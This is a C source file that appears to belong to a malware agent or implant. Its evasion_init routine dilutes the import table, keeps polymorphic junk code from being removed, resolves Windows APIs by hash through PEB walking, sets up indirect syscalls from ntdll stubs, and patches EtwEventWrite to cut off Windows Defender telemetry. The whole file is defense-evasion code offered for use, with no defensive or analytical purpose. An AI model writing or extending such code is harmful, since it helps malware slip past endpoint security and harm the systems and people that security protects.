#include "zerin.h"

#ifdef _DEBUG
#include <stdio.h>
#endif

// ============================================================================
// Evasion subsystem initialization and cleanup.
//
// Called once at agent startup to prepare runtime API resolution
// and verify encrypted string table integrity.
// ============================================================================

// Pull in junk code so it's not stripped by the linker
extern void poly_junk_init(void);
extern void import_dilute_touch(void);

int evasion_init(void) {
#ifdef _WIN32
    // Force benign imports into IAT
    import_dilute_touch();

    // Initialize polymorphic junk code (prevents dead code elimination)
    poly_junk_init();

    // Verify we can resolve at least one API via PEB walking.
    // This serves as a self-test of the syscall resolution engine.
    void *ntdll = get_module_by_hash(HASH_NTDLL);
    if (!ntdll) {
        // PEB walking failed — likely an unusual environment.
        // Continue anyway; direct imports still work as fallback.
        return 0;
    }

    // Initialize indirect syscall engine: extract SSNs from ntdll stubs
    // and locate a syscall;ret gadget. Non-fatal — if this fails, the
    // agent falls back to RESOLVE_API() for Nt* calls.
    if (indirect_syscalls_init() == 0) {
#ifdef _DEBUG
        printf("[EVASION] Indirect syscalls initialized successfully\n");
#endif
    } else {
#ifdef _DEBUG
        printf("[EVASION] Indirect syscalls init failed — using RESOLVE_API fallback\n");
#endif
    }

    // Patch EtwEventWrite to prevent Windows Defender runtime telemetry
    evasion_patch_etw();
#endif
    return 0;
}

void evasion_cleanup(void) {
    // Nothing to clean up currently.
    // Future: release any hooked trampolines, restore patched bytes, etc.
}
